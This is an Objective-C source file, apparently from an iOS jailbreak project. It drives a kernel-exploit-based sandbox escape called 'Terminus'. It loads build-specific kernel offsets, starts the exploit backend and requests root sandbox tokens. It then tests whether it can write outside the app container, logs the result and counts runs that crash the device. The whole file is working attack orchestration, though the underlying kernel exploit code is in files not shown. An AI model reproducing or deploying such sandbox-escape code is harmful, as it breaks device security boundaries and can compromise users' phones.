#import "terminus_bridge.h"

#import <Foundation/Foundation.h>
#import <fcntl.h>
#import <sys/sysctl.h>
#import <unistd.h>

#import "kexploit/terminus_backend.h"
#import "kexploit/terminus_sbx.h"
#import "kexploit/offsets.h"

static NSArray<NSString *> *gConsumedPaths;
static NSString *gLastStatus = @"";

static NSString *SysctlString(const char *name) {
    char value[128] = {0};
    size_t size = sizeof value - 1;
    if (sysctlbyname(name, value, &size, NULL, 0) != 0) return nil;
    return @(value);
}

static NSURL *StateURL(NSString *name) {
    NSURL *documents = [NSFileManager.defaultManager
        URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask]
        .firstObject;
    return [documents URLByAppendingPathComponent:name];
}

// One-line outcome in Documents/terminus_status.txt, readable from Files or
// Filza when no console is attached.
static void RecordStatus(NSString *status) {
    gLastStatus = [status copy] ?: @"";
    NSLog(@"[Terminus] %@", status);
    NSString *line = [NSString stringWithFormat:@"%@ %@ %@ %@\n", [NSDate date],
        SysctlString("hw.machine") ?: @"?", SysctlString("kern.osversion") ?: @"?",
        status];
    [line writeToURL:StateURL(@"terminus_status.txt") atomically:YES
            encoding:NSUTF8StringEncoding error:nil];
}

static BOOL CanWriteOutsideContainer(void) {
    int fd = open("/var/mobile/.sbx_check", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return NO;
    close(fd);
    unlink("/var/mobile/.sbx_check");
    return YES;
}

static void AdoptRoots(void) {
    gConsumedPaths = @[@"/", @"/private/var"];
}

bool terminus_os_supported(void) {
    // Cyanide's Terminus table is exact machine/build based. Unknown targets
    // fall back to Samae's non-Terminus routes instead of starting an ANE
    // chain with a guessed layout.
    return terminus_backend_target_supported();
}

bool terminus_consume_cached_tokens(void) {
    NSString *error = nil;
    if (!terminus_sbx_escape(&error)) return false;
    if (!CanWriteOutsideContainer()) return false;
    AdoptRoots();
    RecordStatus(@"OK: cached Terminus sandbox tokens consumed");
    return YES;
}

// A run that takes the device down never reaches the cleanup below, so the
// counter survives. After two such runs Terminus stays off until the user
// deletes Documents/.terminus_attempts.
static const NSInteger kMaximumUnfinishedAttempts = 2;

int terminus_sandbox_escape(void) {
    @autoreleasepool {
        gConsumedPaths = nil;
        gLastStatus = @"";
        if (!terminus_backend_target_supported()) {
            RecordStatus(@"disabled: this iOS 27 build has no Cyanide Terminus target");
            return -11;
        }

        NSURL *attemptsURL = StateURL(@".terminus_attempts");
        NSInteger attempts = [[NSString stringWithContentsOfURL:attemptsURL
            encoding:NSUTF8StringEncoding error:nil] integerValue];
        if (attempts >= kMaximumUnfinishedAttempts) {
            RecordStatus([NSString stringWithFormat:
                @"disabled: %ld earlier runs did not finish. Delete "
                @"Documents/.terminus_attempts to try again.", (long)attempts]);
            return -10;
        }
        [[NSString stringWithFormat:@"%ld\n", (long)attempts + 1]
            writeToURL:attemptsURL atomically:YES encoding:NSUTF8StringEncoding
                 error:nil];

        // Cyanide's offsets.m sets the process, VM and thread layout fields
        // used by its kutils/RemoteCall layer for this exact build.
        offsets_init();

        NSString *backendError = nil;
        if (!terminus_backend_is_active()) {
            int status = terminus_backend_start();
            if (status != 0 || !terminus_backend_is_active()) {
                backendError = @"Terminus could not start. Check the kernelcache, network and device support.";
            }
        }

        BOOL escaped = NO;
        if (!backendError) {
            NSString *failure = nil;
            escaped = terminus_sbx_escape(&failure);
            if (!escaped) {
                backendError = failure.length ? failure
                    : @"Terminus did not issue the root sandbox tokens.";
            }
        }

        [NSFileManager.defaultManager removeItemAtURL:attemptsURL error:nil];
        if (!escaped) {
            RecordStatus([NSString stringWithFormat:@"Terminus init failed: %@",
                backendError ?: @"unknown error"]);
            return -1;
        }

        BOOL canWrite = CanWriteOutsideContainer();
        AdoptRoots();
        RecordStatus(canWrite ? @"OK: Terminus sandbox tokens consumed" :
            @"Terminus tokens issued but the sandbox is still closed");
        return canWrite ? 0 : -3;
    }
}

NSArray<NSString *> *terminus_consumed_paths(void) {
    return gConsumedPaths ?: @[];
}

NSString *terminus_last_status(void) {
    return gLastStatus ?: @"";
}
